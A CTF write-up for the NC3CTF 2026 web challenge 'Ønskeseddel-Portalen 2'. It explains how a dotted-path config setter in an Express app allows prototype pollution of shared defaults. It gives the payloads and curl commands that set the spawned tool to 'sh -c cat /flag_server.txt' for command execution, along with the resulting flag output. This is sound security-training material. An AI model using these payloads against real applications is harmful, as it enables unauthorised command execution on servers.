# Ønskeseddel-Portalen 2: Indpakningsmaskinen — writeup

| | |
| --- | --- |
| CTF | NC3CTF 2026 |
| CTFd id | 20 |
| Category | Web (tag medium) |
| Difficulty | medium |
| Points | 1000 (dynamic) |
| Flag | `NC3{pr0t0typ3_p0lluti0n_under_juletræet_giver_nissen_shell}` |

Part 2 of the pair. Same attachment and the same Flight Ops instance as
[part 1](../Ønskeseddel_Portalen_1_Kontrolrummet/writeup.md), so start there for the app tour
and the admin gate.

## The machine

Two admin routes share one object:

```js
const wrapDefaults = { tool: 'tar', toolArgs: null };

app.post('/admin/config/set', requireAdmin, (req, res) => {
  const { path: pathStr, value } = req.body || {};
  const machineConfig = Object.create(wrapDefaults);   // prototypically inherits the defaults
  machineConfig.format = { color: 'rød', paper: 'glans' };
  machineConfig.label = 'Til: ...';
  setPath(machineConfig, pathStr, value);              // dotted path assignment
  res.json({ ok: true, config: machineConfig });
});

app.post('/admin/wrap', requireAdmin, (req, res) => {
  const ws = Object.create(wrapDefaults);
  ws.format = 'tar.gz';
  const tool = ws.tool || 'tar';
  const args = Array.isArray(ws.toolArgs) ? ws.toolArgs : ['czf','/tmp/gaver.tar.gz','-C','/app','wrapdata'];
  const result = spawnSync(tool, args, { cwd: '/tmp', timeout: 5000, encoding: 'utf8' });
  res.type('text/plain').send(`exit: ${result.status}\nstdout:\n${result.stdout}\nstderr:\n${result.stderr}\n`);
});
```

`machineConfig` is created *from* `wrapDefaults`, so each config write lands on a fresh object
whose prototype is the shared defaults. `setPath` walks a dotted path with `cur = cur[p]`, and
that read goes through the prototype chain. The path `__proto__.tool` therefore moves `cur` to
`wrapDefaults` itself and assigns there — the config is not per-session at all, it rewrites the
defaults every later wrap reads.

## Chain

1. Promote the session with part 1: `POST /api/preferences` `{"__proto__":{"isAdmin":true}}`.
2. Replace the tool and its argument vector on the shared defaults:
   - `POST /admin/config/set` `{"path":"__proto__.tool","value":"sh"}`
   - `POST /admin/config/set` `{"path":"__proto__.toolArgs","value":["-c","cat /flag_server.txt"]}`
3. Run the machine: `POST /admin/wrap`.

```bash
H=onskeseddel-portalen-<hash>-ctf.challs.challenges-nc3ctf.dk
curl -s -b jar -X POST -H 'Content-Type: application/json' \
     -d '{"path":"__proto__.tool","value":"sh"}' https://$H/admin/config/set
curl -s -b jar -X POST -H 'Content-Type: application/json' \
     -d '{"path":"__proto__.toolArgs","value":["-c","cat /flag_server.txt"]}' https://$H/admin/config/set
curl -s -b jar -X POST https://$H/admin/wrap
```

```
exit: 0
stdout:
NC3{pr0t0typ3_p0lluti0n_under_juletræet_giver_nissen_shell}
```

Verified on instance `onskeseddel-portalen-161e97b02449d656-ctf`.

## What mattered

- `tool` and `toolArgs` are read off `ws`, an object created from `wrapDefaults`, so anything
  written onto the shared defaults becomes the command line for the next wrap.
- `Array.isArray(ws.toolArgs)` means the argument vector must be submitted as a JSON array; a
  plain string falls back to the `tar` defaults.
- The path traversal is only one level deep — `__proto__` is read through the prototype chain
  by `cur = cur[p]`, and the final assignment lands on the prototype object.
- `/admin/wrap` echoes `stdout`, so the command only has to print. The container runs as
  `node` and `/flag_server.txt` is mode `0444`.

## Artifacts

- App source: `challenges/Ønskeseddel_Portalen_1_Kontrolrummet/work/web_onskeseddel-portalen/app.js`
  (both parts ship the same zip)
- Notes: `challenges/Ønskeseddel_Portalen_2_Indpakningsmaskinen/notes.md`
